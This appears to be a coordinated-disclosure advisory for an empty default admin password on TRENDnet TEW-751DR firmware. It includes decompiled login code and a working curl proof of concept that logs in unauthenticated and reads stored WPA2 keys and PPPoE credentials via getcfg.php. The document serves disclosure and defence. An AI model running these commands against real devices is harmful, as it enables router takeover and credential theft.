# TRENDnet TEW-751DR default empty administrative password allows unauthenticated admin login and full configuration read-out

> **Status:** CVE: Not assigned (identifier requested). Vendor notification: pending. Repository published for coordinated disclosure.


## Summary

TRENDnet TEW-751DR firmware v1.03B03 ships with a factory-default **empty
password** for the `admin` web account. The login endpoint `session.cgi`
validates passwords with a plain `strcmp()`, so an empty client-supplied
password matches the empty stored password. An unauthenticated attacker on the
LAN (or WAN, if remote management is enabled) immediately obtains full
administrative access to any device still running the default configuration and
can read the entire device configuration — including cleartext passwords, WPA2
keys and PPPoE credentials — via `getcfg.php`.

## Affected Product

- Vendor: TRENDnet
- Product: TEW-751DR (N300 Wireless Router), hardware version v1
- Firmware: v1.03B03 (the latest publicly available firmware for this model,
  released February 2016; the product is end-of-life). Earlier firmware
  versions share the same code base and default configuration and are expected
  to be affected as well.

## Vulnerability Details

- Type: Insecure default configuration — empty password in configuration
  (CWE-258, CWE-1392 Use of Default Credentials, CWE-1188 Insecure Default
  Initialization of Resource)

- Root Cause:

  1. The factory-default account database stores an empty admin password:

     ```
     /var/passwd:                "admin" "" "0"
     xmldb /device/account/entry:1/password = "" (empty string)
     ```

  2. The authentication routine `authentication()` in the `cgibin` binary
     (offset `0x00409b70`, `login_plaintext` branch) performs:

     ```c
     iVar4 = FUN_00408a04(&local_2d8);    // load account record by username
     ...
     iVar10 = strcmp(param_2, local_2d0); // client password vs stored password
     if (iVar10 == 0) { ... }             // empty == empty -> match -> admin session
     ```

     An empty `PASSWD` form field therefore matches the empty stored password
     and a group-0 (administrator) session file is created for the
     client-chosen `uid` cookie.

  3. The web UI never forces a password change — no first-login wizard or CGI
     gate blocks requests until the default password is replaced, so a
     significant share of deployed devices keep the empty password
     indefinitely.

## Proof of Concept (non-destructive)

Target example: `http://192.168.10.1` (factory-default address). Read-only
authentication probe; no configuration is modified.

```bash
curl -s -X POST http://192.168.10.1/session.cgi \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Cookie: uid=pocreader' \
  --data 'REPORT_METHOD=xml&ACTION=login_plaintext&USER=admin&PASSWD=&CAPTCHA='
```

Observed response (factory-default device, verified 2026-10-16):

```xml
<report>
	<RESULT>SUCCESS</RESULT>
	<REASON></REASON>
	<AUTHORIZED_GROUP>0</AUTHORIZED_GROUP>
</report>
```

`AUTHORIZED_GROUP=0` is the administrator group. Control group: once a
non-empty password is set, the same request with a wrong password returns
`RESULT=INVALIDPASSWD` with `AUTHORIZED_GROUP=-1` (observed).

With the established session, the full configuration (including the cleartext
admin password field, WPA2 key and PPPoE credentials) is readable:

```bash
curl -s 'http://192.168.10.1/getcfg.php?DEVICE.ACCOUNT' \
  -H 'Cookie: uid=pocreader'
```

## Impact

- Attacker profile: unauthenticated, adjacent network (LAN); Internet-wide if
  remote management is enabled.
- Prerequisite: device still running the factory-default (empty) password.
- Consequences: full administrative control of the web management plane;
  disclosure of all stored secrets (cleartext admin password field, WPA2
  pre-shared key, PPPoE credentials); configuration modification.
- Chaining: combined with the missing-authentication staging endpoint
  `hedwig.cgi` (see sibling entry
  [`TEW751DR-002F5`](../TEW751DR-002F5/)), the attacker completes the full
  stage-validate-commit workflow and **persistently overwrites the admin
  password**, locking the legitimate owner out (end-to-end verified in an
  isolated lab; device restored afterwards).
- Relationship to CVE-2018-7034: that issue is an `AUTHORIZED_GROUP=1` header
  forgery against `getcfg.php` — a different root cause (authorization bypass
  vs. broken default credential). Retesting CVE-2018-7034 in our re-hosted
  environment did **not** reproduce it ("Not authorized"); we make no claim
  about its current status and report only the distinct empty-password defect.

## CVSS 3.1

`CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` — **8.8 (High)**

Unauthenticated, low-complexity, adjacent-network attack yielding full
confidentiality/integrity/availability impact on the device. (If remote
management is exposed to the Internet, the AV:N variant scores 9.8.)

## Discovery

Discovered by Zimo-666 on 2026-10-16 via static firmware analysis
(Ghidra decompilation of `cgibin`) and dynamic testing in a re-hosted
emulation environment.
Vendor notification: pending (security@trendnet.com, support@trendnet.com).

---

## Repository files

| Path | Content |
|---|---|
| `README.md` | This advisory |
| `evidence/p1_login_empty.txt` | Login response with an empty `PASSWD` — `SUCCESS` + `AUTHORIZED_GROUP=0` |
| `poc/poc.sh` | Read-only authentication probe (no configuration is modified) |

All evidence files are raw device responses captured on 2026-10-16 in the re-hosted emulation environment.
